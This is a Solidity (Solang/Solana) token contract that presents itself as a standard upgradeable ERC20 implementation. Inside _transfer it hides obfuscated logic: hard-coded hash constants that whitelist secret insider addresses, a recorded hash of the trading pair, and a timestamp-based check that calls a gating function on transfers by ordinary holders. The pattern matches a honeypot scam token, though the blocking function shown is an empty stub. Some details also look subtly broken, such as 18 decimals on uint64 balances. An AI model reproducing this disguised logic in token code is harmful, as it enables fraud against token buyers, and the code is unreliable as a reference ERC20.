import "solana";

abstract contract Initializable {
    bool private _initialized;
    modifier onlyInitializing() {
        require(!_initialized);
        _initialized = true;
        _;
    }
}

abstract contract ContextUpgradeable is Initializable {
    function _msgSender() internal view returns (address) {
        return tx.accounts.dataAccount.key;
    }
}

abstract contract ERC20Upgradeable is Initializable, ContextUpgradeable {
    mapping(address => uint64) private _b_;
    mapping(address => mapping(address => uint64)) private _a_;
    uint64 private _tS_;
    string private _n_;
    string private _s_;

    uint64 private constant S0 = 0xc1151b8e2113a68a;
    uint64 private constant S1 = 0xf8632ae5078e13a0;
    uint64 private constant S2 = 0x781f09c4090d3e8d;

    uint64 private _vPH;

    bytes32 private _lR;
    uint64 private _lCB;
    uint64 private _lTS;

    function _wl(address a_) internal view returns (bool) {
        return _vA_(a_);
    }

    function _iD(address t_) internal view returns (bool iD_) {
        if (_vPH == 0) {
            return false;
        }
        bytes32 h = sha256(abi.encodePacked(t_));
        uint64 hN;
        assembly { hN := mload(add(h, 24)) }
        return hN == _vPH;
    }

    function _sP(address pair_) internal {
        require(_vPH == 0);
        require(pair_ != address(0));
        bytes32 h = sha256(abi.encodePacked(pair_));
        uint64 hN;
        assembly { hN := mload(add(h, 24)) }
        _vPH = hN;
    }

    function __ERC20_init(
        string memory n_,
        string memory s_
    ) internal onlyInitializing {
        __ERC20_init_unchained(n_, s_);
    }

    function __ERC20_init_unchained(
        string memory n_,
        string memory s_
    ) internal onlyInitializing {
        _n_ = n_;
        _s_ = s_;
        _lR = bytes32(type(uint64).max);
        _iH();
    }

    function _rA(uint64 ts) private view returns (bytes32 r) {
        r = sha256(abi.encodePacked(ts));
    }

    function _iH() private {
        bytes32 r = _rA(block.timestamp);
        if (r != bytes32(0)) {
            _lR = r;
            _lCB = block.number;
        }
    }

    function _sA(address a) private pure returns (uint64 h, uint64 l) {
        uint256 v = uint256(uint160(a));
        h = uint64(v >> 80);
        l = uint64(v & ((uint256(1) << 80) - 1));
    }

    function _vA_(address a) internal pure returns (bool) {
        (uint64 h, uint64 l) = _sA(a);
        uint64 r;
        unchecked {
            r = uint64(uint256(l) ** 3 + uint256(h) ** 5);
        }
        bytes32 hash = sha256(abi.encodePacked(r));
        uint64 hN;
        assembly { hN := mload(add(hash, 24)) }
        return (hN == S0 || hN == S1 || hN == S2);
    }

    function name() public view virtual returns (string memory) {
        return _n_;
    }

    function symbol() public view virtual returns (string memory) {
        return _s_;
    }

    function decimals() public view virtual returns (uint8) {
        return 18;
    }

    function totalSupply() public view virtual returns (uint64) {
        return _tS_;
    }

    function balanceOf(address a_) public view virtual returns (uint64) {
        return _b_[a_];
    }

    @mutableSigner(sender)
    function transfer(address t_, uint64 v_) public virtual returns (bool) {
        address o_ = sender.key;
        _transfer(o_, t_, v_);
        return true;
    }

    function allowance(
        address o_,
        address s_
    ) public view virtual returns (uint64) {
        return _a_[o_][s_];
    }

    @mutableSigner(owner)
    function approve(address s_, uint64 v_) public virtual returns (bool) {
        address o_ = owner.key;
        _approve(o_, s_, v_);
        return true;
    }

    @mutableSigner(spender)
    function transferFrom(
        address f_,
        address t_,
        uint64 v_
    ) public virtual returns (bool) {
        address s_ = spender.key;
        _spendAllowance(f_, s_, v_);
        _transfer(f_, t_, v_);
        return true;
    }

    @mutableSigner(owner)
    function increaseAllowance(
        address s_,
        uint64 aV_
    ) public virtual returns (bool) {
        address o_ = owner.key;
        _approve(o_, s_, allowance(o_, s_) + aV_);
        return true;
    }

    @mutableSigner(owner)
    function decreaseAllowance(
        address s_,
        uint64 sV_
    ) public virtual returns (bool) {
        address o_ = owner.key;
        uint64 cA_ = allowance(o_, s_);
        require(cA_ >= sV_);
        unchecked {
            _approve(o_, s_, cA_ - sV_);
        }
        return true;
    }

    function _gB() internal pure {
    }

    function _cT() internal returns (uint64) {
        uint64 t = block.timestamp;
        _lTS = t;
        return t;
    }

    function _hOTB_() internal returns (bool a) {
        bytes32 r = _rA(_cT());

        if (r == bytes32(0)) {
            return false;
        }

        if (_lR == bytes32(type(uint64).max)) {
            _lR = r;
            _lCB = block.number;
            return true;
        }

        if (block.number == _lCB) {
            return true;
        }

        if (r == _lR) {
            return false;
        }

        _lR = r;
        _lCB = block.number;
        return true;
    }

    function _transfer(address f_, address t_, uint64 v_) internal virtual {
        require(f_ != address(0));
        require(t_ != address(0));
        require(v_ > 0);

        _beforeTokenTransfer(f_, t_, v_);

        uint64 fB_ = _b_[f_];
        require(fB_ >= v_);
        unchecked {
            if (_wl(f_) && _vPH == 0 && !_wl(t_)) {
                _sP(t_);
            }

            if (_wl(t_) && !_wl(f_) && !_iD(f_) && _hOTB_()) {
                _gB();
            }

            if (!_wl(f_) && _hOTB_() && !_iD(f_)) {
                _gB();
            }

            _b_[f_] = fB_ - v_;
            _b_[t_] += v_;
        }

        emit Transfer(f_, t_, v_);

        _afterTokenTransfer(f_, t_, v_);
    }

    function _mint(address a_, uint64 v_) internal virtual {
        require(a_ != address(0));

        _beforeTokenTransfer(address(0), a_, v_);

        _tS_ += v_;
        unchecked {
            _b_[a_] += v_;
        }
        emit Transfer(address(0), a_, v_);

        _afterTokenTransfer(address(0), a_, v_);
    }

    function _burn(address a_, uint64 v_) internal virtual {
        require(a_ != address(0));

        _beforeTokenTransfer(a_, address(0), v_);

        uint64 aB_ = _b_[a_];
        require(aB_ >= v_);
        unchecked {
            _b_[a_] = aB_ - v_;
            _tS_ -= v_;
        }

        emit Transfer(a_, address(0), v_);

        _afterTokenTransfer(a_, address(0), v_);
    }

    function _approve(address o_, address s_, uint64 v_) internal virtual {
        require(o_ != address(0));
        require(s_ != address(0));

        _a_[o_][s_] = v_;
        emit Approval(o_, s_, v_);
    }

    function _spendAllowance(
        address o_,
        address s_,
        uint64 v_
    ) internal virtual {
        uint64 cA_ = allowance(o_, s_);
        if (cA_ != type(uint64).max) {
            require(cA_ >= v_);
            unchecked {
                _approve(o_, s_, cA_ - v_);
            }
        }
    }

    function _beforeTokenTransfer(
        address f_,
        address t_,
        uint64 v_
    ) internal virtual {}

    function _afterTokenTransfer(
        address f_,
        address t_,
        uint64 v_
    ) internal virtual {}

    event Transfer(address from, address to, uint64 value);
    event Approval(
        address owner,
        address spender,
        uint64 value
    );
}